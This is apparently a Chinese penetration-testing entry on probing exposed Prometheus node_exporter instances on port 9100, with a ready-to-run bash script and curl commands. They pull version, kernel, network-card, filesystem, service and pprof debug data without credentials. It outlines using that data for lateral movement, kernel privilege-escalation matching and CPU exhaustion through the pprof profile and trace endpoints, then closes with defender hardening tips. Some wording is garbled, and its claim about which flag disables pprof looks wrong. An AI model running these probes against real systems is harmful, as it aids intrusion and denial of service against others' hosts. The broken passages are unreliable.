# node_exporter 非预期暴露探测与主机画像（:9100）

## 前置条件
- 目标 9100/TCP 从公网或当前出口可达，无 IP 白名单。
- 目标为 Prometheus node_exporter（Go 二进制），版本 1.x 默认行为即可命中；默认
  `--web.listen-address=:9100`，未配置 `--web.config.file`（即无 basic auth / TLS），
  且未设置 `--web.disable-exporter-metrics` 之类关闭 pprof 的选项（pprof 由 Go
  net/http/pprof 默认注册在 mux 上）。
- 不需要任何凭据、Cookie、客户端证书。

## 一键探测脚本
```bash
#!/usr/bin/env bash
# node_exporter_probe.sh <ip[:port]> [port]
set -u
H=${1:?usage: $0 <ip> [port]}; P=${2:-9100}
BASE="http://${H}:${P}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
OUT=./ne_out; mkdir -p "$OUT"

echo "== 0) 端口与 HTTP 指纹 =="
curl -sS --noproxy '*' -m 10 -A "$UA" -o /dev/null -w 'root code=%{http_code} size=%{size_download}\n' "$BASE/"

echo "== 1) /metrics：版本 + 主机画像 =="
curl -sS --noproxy '*' -m 20 -A "$UA" "$BASE/metrics" -o "$OUT/metrics.txt" \
     -w 'code=%{http_code} size=%{size_download}\n'
grep -m1 '^node_exporter_build_info' "$OUT/metrics.txt"
grep -m1 '^node_uname_info'          "$OUT/metrics.txt"
grep -E '^node_network_info'         "$OUT/metrics.txt"      # 网卡 + MAC（含 docker0/virbr0）
grep -m1 '^node_filesystem_size_bytes' "$OUT/metrics.txt"    # 磁盘布局
grep -m1 '^node_procs_running|^node_processes_state' "$OUT/metrics.txt"
grep -E '^node_systemd_unit_state\{[^}]*state="active"' "$OUT/metrics.txt" | head -5

echo "== 2) /debug/pprof：调试端点是否开放（只读） =="
curl -sS --noproxy '*' -m 10 -A "$UA" "$BASE/debug/pprof/" -o "$OUT/pprof_index.txt" \
     -w 'pprof code=%{http_code} size=%{size_download}\n'
grep -m1 'Types of profiles available' "$OUT/pprof_index.txt"

echo "== 3) /debug/pprof/cmdline：进程路径与启动参数（判断是否真无鉴权） =="
curl -sS --noproxy '*' -m 10 -A "$UA" "$BASE/debug/pprof/cmdline" -o "$OUT/cmdline.bin" \
     -w 'cmdline code=%{http_code} size=%{size_download}\n'
tr '\0' ' ' < "$OUT/cmdline.bin"; echo

echo "== 4) /debug/pprof/heap?debug=1：运行态/内存画像（只读） =="
curl -sS --noproxy '*' -m 20 -A "$UA" "$BASE/debug/pprof/heap?debug=1" -o "$OUT/heap.txt" \
     -w 'heap code=%{http_code} size=%{size_download}\n'
```

## 手工最小复现（三条 curl）
```bash
curl -s  http://TARGET:9100/metrics | grep -E '^node_exporter_build_info|^node_uname_info'
curl -si http://TARGET:9100/debug/pprof/          # 期望 200 + "Types of profiles available"
curl -s  http://TARGET:9100/debug/pprof/cmdline | tr '\0' ' '   # 期望二进制绝对路径
```

## 判据
1. `/metrics` 返回 200、`Content-Type: text/plain; version=0.0.4`，体内出现
   `node_exporter_build_info{...}` 与 `node_uname_info{...}` → 确认 node_exporter 且
   版本/内核可直接读。
2. `/debug/pprof/` 返回 200 并列出 allocs / block / goroutine / heap / mutex /
   threadcreate / trace → Go pprof 未关闭（关闭时为 404 或 403）。
3. `/debug/pprof/cmdline` 返回 200，内容为启动命令行（NUL 分隔）→ 可进一步确认
   是否带 `--web.config.file`（无此参数 = 真无鉴权，不是缓存/代理假象）。

## 可从 /metrics 直接取到的高价值画像（实战用）
| 指标 | 提取内容 | 用途 |
|---|---|---|
| node_uname_info | 内核 release、sysname、version(编译时间) | 匹配内核权限边界提升验证 CVE（如 el7 3.10.0-*） |
| node_os_info | 发行版 PRETTY_NAME / VERSION_ID | 选包管理、判断 EOL |
| node_network_info | 每张网卡 name + MAC + operstate | 识别 eno1/eth0 物理网卡 vs virbr0(KVM)/docker0/br-*(容器)，双物理网卡=多线出口 |
| node_filesystem_* | 挂载点、容量、inode | 找 /data、/home 上传可写位置 |
| node_hwmon_* / node_cpu_info | CPU 型号/核数/温度 | 判断物理机 vs 云主机（云上常缺 hwmon） |
| node_exporter_build_info | exporter 版本、goversion、branch | 版本指纹，判断是否旧版有其它问题 |
| node_systemd_unit_state | active 服务名 | 直接列出跑着的 docker/kubelet/mysql/nginx，省一轮端口-服务映射 |
| node_procs_running / node_processes_state | 进程数 | 判断是否有业务在跑（不是纯监控跳板） |

## 利用面（本条目只到"画像"，不越界）
- **横向选路**：出现 docker0/br-* → 主机上有 docker，容器网段可作为内网横向起点；出现
  virbr0 → KVM/libvirt 宿主，可查 192.168.122.0/24。
- **权限边界提升验证验证输入**：`node_uname_info` 给出精确内核，可对照本地权限边界提升验证 CVE 的版本区间做
  确定性判断（不做凭据强度验证也能推进）。
- **资源消耗（谨慎）**：`/debug/pprof/profile?seconds=30`（CPU profiling）与
  `/debug/pprof/trace?seconds=10` 每次调用在目标上造成 10~30s 的采样开销，可被用来
  耗尽 CPU；**验证时不要用这两个端点**，它们会改变目标状态且不增加证据价值。
- `/debug/pprof/heap?debug=1` 体积可达数 MB（本例 3.0MB），内含 goroutine 栈与字符串，
  偶尔能直接读到被加载的配置路径/URL，值得 grep 关键业务词。

## 失败时的常见原因
- :9100 只对监控网段/内网开放 → 公网 SYN 超时或 RST；需从内网入口（如 server-side request validation/内网代理）
  回连。
- 前置 nginx/云防火墙做 IP 白名单 → 403 或自定义 404 页。
- 已启用 TLS（`--web.config.file` 配了 tls_server_config）→ http 请求返回 400
  "Client sent an HTTP request to an HTTPS server"，改 `curl -k https://...` 再试。
- 路径被改：部分部署加了 `--web.telemetry-path=/metrics2` 或用 pushgateway 反代，
  先 GET `/` 看是否 200 的 "Metrics" 首页再定路径。
- 命中 404 但 /metrics 200 → 只是 pprof 被关（编译时去掉了 net/http/pprof 或用了
  `--web.disable-exporter-metrics`），此时仅剩 info-expose，不构成资源消耗面。

## 收敛建议（给防守方）
`--web.config.file` 配 basic auth + TLS；监听改 `127.0.0.1:9100` 或仅安全组放行监控
网段；pprof 用 `--web.disable-exporter-metrics` 或独立 mux 隔离。
